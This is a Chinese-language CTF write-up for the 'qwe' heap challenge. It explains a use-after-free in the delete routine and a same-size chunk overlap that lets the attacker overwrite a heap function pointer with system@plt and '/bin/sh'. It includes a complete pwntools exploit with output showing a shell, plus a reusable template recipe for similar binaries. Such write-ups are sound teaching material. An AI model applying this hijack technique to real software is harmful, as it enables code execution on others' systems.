# qwe — 堆 UAF + 结构体/内容块重叠 → 改写函数指针拿 shell

> DASCTF / 堆入门 demo 类型题（菜单：Create / Delete / Print / Exit）
> 二进制：`qwe`，ELF64 x86-64，**stripped**（无符号名）
> 保护：**Full RELRO / Canary / NX / No PIE**
> 利用：**无需溢出、无需 edit、无需 libc 泄漏**，纯 UAF + 堆块重叠 + 间接调用劫持

---

## 0. 落地位置

离线库目录：`CTF_exp汇总_离线\14_qwe_UAF结构体堆块重叠_改函数指针\`

| 文件 | 说明 |
|---|---|
| `wp.md` | 本文件 |
| `exp_最简版.py` | 20 行版，远端地址单独一行 |
| `exp_本地验证版.py` | 自动跑 3 次验证，输出 PWNED_OK |
| `反编译记录.md` | 全部关键函数伪代码（原版 + 补类型后的干净版） |
| `qwe` | 题目二进制 |

---

## 1. 保护检查

```
RELRO:   Full RELRO      → GOT 不可写，别想改 GOT
Canary:  found
NX:      enabled
PIE:     No PIE (0x400000)  → 二进制内地址固定，system@plt 和 "/bin/sh" 都是硬编码
Symbols: 无（stripped）
```

**Full RELRO 直接堵死了 GOT 劫持**，所以这题必须走堆上的函数指针。

---

## 2. 程序功能

菜单（`sub_4009D2`）：

```
==============================
 This is a heap exploit demo
==============================
1. Create something
2. Delete something
3. Print something
4. Exit
==============================
Now the time is <date>          ← 这里每轮都 system("date")，是干扰项！
Your choice:
```

> **坑点**：菜单里每轮都调用 `system("date")`。初看会以为“print 里有 call 能触发 system”，
> 实际上那只是显示时间。真正的 `system` 在 **PLT 0x4007a0**，需要我们自己把函数指针指过去。

## 3. 全局数据结构

```c
void *ptr[5];          // 全局数组，每个元素是一个"结构体块"的地址
int   dword_60204C;    // 已创建的块数（只增不减！delete 不递减）
```

每个条目在堆上是**两个独立的块**：

```
ptr[i] ──► [ 结构体块 ]  malloc(0x10)  → chunk 大小 0x20
              +0x00: content 指针 ────► [ 内容块 ]  malloc(size)
              +0x08: fn 指针（默认 sub_40098A）
```

- 结构体块固定 `malloc(0x10)` → 0x20 bin
- 内容块大小由用户输入的 `size` 决定（`atoi` 转换，**无任何范围校验**）

---

## 4. 三个关键函数（先补类型，再读）

### 4.1 在 IDA 里补类型（强烈建议）

原版伪代码因为 stripped 会写成 `*(void **)*(&ptr + v1)` 这种套娃。光标放 `ptr` 上按 **Y**，输入：

```c
struct { char *content; void (*fn)(char *); } *ptr[5];
```

然后 **F5** 刷新，立刻变成下面这种干净版本。（原作者就是这么读的——没人对着 raw cast 硬啃。）

### 4.2 create（sub_400A78）

```c
if ( dword_60204C <= 5 )
{
  for ( i = 0; i <= 4; ++i )
  {
    if ( !ptr[i] )
    {
      ptr[i] = malloc(0x10uLL);         // 结构体块，恒定 0x20 chunk
      ptr[i]->fn = sub_40098A;          // 函数指针默认为"打印内容"
      puts("Please input size: ");
      read(0, buf, 8uLL);
      v3 = atoi(buf);                   // ← 无符号/范围校验都没有
      ptr[i]->content = malloc(v3);
      puts("Please input content: ");
      read(0, ptr[i]->content, v3);     // 读入长度 == 分配长度，正常不溢出
      ++dword_60204C;
      return ...;
    }
  }
}
else
  puts("The list is full");
```

**注意：这里分配和读取用的是同一个 `v3`，所以“溢出”不是这题的洞。**

### 4.3 delete（sub_400BAE）—— 核心漏洞

```c
puts("Please input list index: ");
read(0, buf, 4uLL);
v1 = atoi(buf);
if ( v1 >= 0 && v1 < dword_60204C )
{
  if ( ptr[v1] )
  {
    free(ptr[v1]->content);    // ① 先 free 内容块
    free(ptr[v1]);             // ② 再 free 结构体块
    // ★★★ 没有 ptr[v1] = NULL; ★★★
  }
}
else
  puts("Out of bound!");
```

**free 之后不把 `ptr[v1]` 置空 = 悬空指针 = UAF。** 而且 `dword_60204C` 也不递减，
所以后面的下标检查依然放行。

### 4.4 print（sub_400C66）—— 劫持点

```c
if ( v1 >= 0 && v1 < dword_60204C )
{
  if ( ptr[v1] )
    ptr[v1]->fn(ptr[v1]->content);
}
else
  puts("Out of bound!");
```

对应汇编：

```asm
mov  rax, [ptr + v1*8]    ; rax = 结构体地址
mov  rax, [rax + 8]       ; rax = 结构体->fn  → 调用目标
mov  rdx, [ptr + v1*8]
mov  rdx, [rdx]           ; rdx = 结构体->content → 参数
mov  rdi, rdx             ; x86-64 第一个参数放 rdi
call rax                  ; 间接调用
```

### ★ 理解速记（回顾用）

> `ptr[v1]->fn` 是**函数名**（准确说是"指向要调用函数的指针"），
> `(ptr[v1]->content)` 是**参数**。
>
> 所以 `ptr[v1]->fn(ptr[v1]->content);` 就是：
> **调用「结构体里存的函数」，把「结构体里存的内容指针」当参数传进去。**
>
> 正常情况：`sub_40098A(内容)` → printf("Content is '%s'")
> 被我们改写后：`system("/bin/sh")`

结构体就像个遥控器：`[+0]` 是"要操作的东西"，`[+8]` 是"按哪个按钮"。
程序按按钮的方式是 `call [结构体+8]`，第一个参数取 `[结构体+0]`。
我们把这个遥控器换掉，它就按我们写的指令执行。

---

## 5. 漏洞三件套（缺一不可）

| # | 缺陷 | 缺了会怎样 |
|---|---|---|
| ① | delete 不把 `ptr[i]` 置 NULL | 悬空指针没了，找不到被 free 的结构体 |
| ② | 结构体固定 0x20，内容也能是 0x20 → **同 bin 可互换** | 内容块永远拿不到结构体那块内存 |
| ③ | print 用结构体里的**函数指针 + 参数**间接调用 | 改了结构体也没东西可劫持 |

> 注意：“申请两次堆块”本身**不是漏洞**，很正常。洞是“free 后不清指针 + 同尺寸可重叠 + 间接调用”。

---

## 6. 堆布局推演（为什么第二块 content 要 0x30）

### 6.1 前置知识

- `malloc(0x10)` → chunk 总大小 **0x20**；`malloc(0x30)` → **0x40**
- 空闲块按**大小**进不同的 bin（glibc 2.26+ 先 tcache，2.23 是 fastbin）
- **free 插到链表头，malloc 从链表头取（LIFO）**，所以顺序完全确定、可控制
- create 内部**先 malloc 结构体、后 malloc 内容**

### 6.2 逐步推演

给块起名：结构体0 / 内容0 / 结构体1 / 内容1（地址为示意）。

| 步骤 | 代码 | 0x20 空闲链表状态 | 说明 |
|---|---|---|---|
| ① | `create(0x10)` | — | 结构体0、内容0 都是 0x20；`ptr[0]=结构体0` |
| ② | `create(0x30)` | — | 结构体1 是 0x20；**内容1 是 0x40 → 去 0x40 bin** |
| ③ | `delete(0)` | `内容0` → `结构体0 → 内容0` | free 内容再 free 结构体，结构体在链头；**ptr[0] 仍指结构体0** |
| ④ | `delete(1)` | `结构体1 → 结构体0 → 内容0` | 内容1 进 0x40 bin 不干扰；结构体1 压到链头，**结构体0 退到第 2 位** |
| ⑤ | `create(0x10, ...)` | 清空 | 第 1 次 malloc 结构体拿**结构体1**；第 2 次 malloc 内容拿**结构体0** ← 覆盖目标 |
| ⑥ | `print(0)` | — | `ptr[0]` 还是结构体0 的地址，内容已被我们写成 `{"/bin/sh", system}` → shell |

### 6.3 关键点问答

**Q：为什么“内容”不能直接拿到链头的结构体0？**
因为 create 里结构体永远先 malloc、永远吃链头；内容只能吃第 2 位。

**Q：为什么必须垫一个结构体1？**
就是要让它占掉链头，把结构体0 挤到第 2 位。否则第 1 次 malloc 会把结构体0 拿回去**并重新初始化**
（`fn = sub_40098A`），你写不进去。

**Q：为什么内容1 要 0x30？**
如果它也是 0x20，`delete(1)` 会把内容1 也压进 0x20 链表，顺序变成
`结构体1 → 内容1 → 结构体0 → 内容0`，结构体0 掉到第 3 位，就覆盖不到了。
给它 0x30 是让它去 **0x40 bin**，这样 `delete(1)` 只往 0x20 链表里压结构体1 一块。

---

## 7. 利用步骤

```
create(0x10, b'AAAA'*4)                  ← 造靶子：结构体0 + 内容0
create(0x30, b'BBBB'*12)                 ← 造牺牲品：结构体1（内容1 去 0x40 bin）
delete(0)                                ← 0x20 bin: 结构体0 -> 内容0（ptr[0] 悬空）
delete(1)                                ← 0x20 bin: 结构体1 -> 结构体0 -> 内容0
create(0x10, p64(0x602010)+p64(0x4007a0))← 结构体拿结构体1，内容拿结构体0 → 改写
print(0)                                 ← system("/bin/sh")
```

写进结构体0 的 16 字节：

```
[ +0x00 ] = 0x602010   → 题目自带的 "/bin/sh"
[ +0x08 ] = 0x4007a0   → system@plt
```

---

## 8. 完整 exp（可直接跑通）

### 8.1 最简版（本地/远端通用）

```python
from pwn import *
context(arch='amd64', os='linux')
elf = ELF('./qwe')
system_plt = elf.plt['system']      # 0x4007a0
binsh = 0x602010                    # 题目自带的 "/bin/sh"
io = process('./qwe')               # 远端: io = remote('IP', PORT)

def create(size, data):
    io.sendlineafter(b'Your choice: ', b'1')
    io.sendlineafter(b'Please input size: ', str(size).encode())
    io.sendafter(b'Please input content: ', data)

def delete(idx):
    io.sendlineafter(b'Your choice: ', b'2')
    io.sendlineafter(b'Please input list index: ', str(idx).encode())

def show(idx):
    io.sendlineafter(b'Your choice: ', b'3')
    io.sendlineafter(b'Please input list index: ', str(idx).encode())

create(0x10, b'AAAA' * 4)
create(0x30, b'BBBB' * 12)
delete(0)
delete(1)
create(0x10, flat([binsh, system_plt]))
show(0)
io.interactive()
```

### 8.2 实测结果（Kali 本地）

```
[*] './qwe'  RELRO: Full RELRO  Canary: found  NX: enabled  PIE: No PIE
attempt 0: PWNED_OK
attempt 1: PWNED_OK
attempt 2: PWNED_OK
uid=1000(kali) gid=1000(kali) ...
```

---

## 9. 踩坑对照

| 现象 | 原因 | 解决 |
|---|---|---|
| `system` 被调用但 `/bin/sh: ho: not found`（前 2 字符被吃） | `show(0)` 后**立刻**发命令，`system()` 启动 sh 有竞态 | `show(0)` 里加 `sleep(0.3)`，或直接 `interactive()` |
| IDA 一按 F5 就出 `// positive sp value has been detected, the output may be wrong!` 且只给简陋版 | 光标停在 **`_start`（0x4007F0）** 上，CRT 启动代码栈模型天然不平衡 | 双击 `_start` 里的 `mov rdi, offset main` 跳到 **main = 0x400D43**，再 F5 |
| 伪代码是 `*(void **)*(&ptr + v1)` 这种套娃，看不懂 | stripped 二进制没有类型信息 | 对 `ptr` 按 Y 输入 `struct { char *content; void (*fn)(char *); } *ptr[5];` 再 F5 |
| 以为 create 有大小校验、以为要溢出 | 看串题了 | 本题 create **没有任何校验**，洞是 UAF + 重叠 |
| 想改 GOT | Full RELRO 不可写 | 改堆上的函数指针 |

---

## 10. 关键地址

| 符号 | 地址 | 说明 |
|---|---|---|
| `system` PLT | `0x4007a0` | 劫持目标 |
| `/bin/sh` 字符串 | `0x602010` | 题目自带 |
| `sub_40098A` | `0x40098A` | 结构体 `fn` 默认值（打印 content） |
| `ptr` 全局数组 | `0x602060` | 5 项，每项 8 字节 |
| `dword_60204C` | `0x60204C` | 已创建块数（只增不减） |
| `main` | `0x400D43` | `_start` 里 `mov rdi, offset main` |
| `_start` | `0x4007F0` | IDA 红警告来源，别在这 F5 |

---

## 11. 通用化：这类题怎么套模板

见离线库 `08_通用exp模板\exp_堆_UAF结构体重叠_改函数指针_通用模板.py`。

识别特征（满足即可套）：

1. 菜单题有 create / delete / print，**没有 edit**
2. 每个条目 malloc 一个“结构体”，内含 `[内容指针][函数指针]`
3. delete 里 `free(内容); free(结构体);` 但**不清空全局数组项**
4. print 里是 `fn(content)` 这种间接调用
5. 结构体块大小与内容块大小可重合（同 bin）

改 5 个地方就能复用：菜单提示串、`fn` 字段偏移、目标函数地址、参数字符串地址、
结构体 malloc 大小（决定固定 bin 大小）。
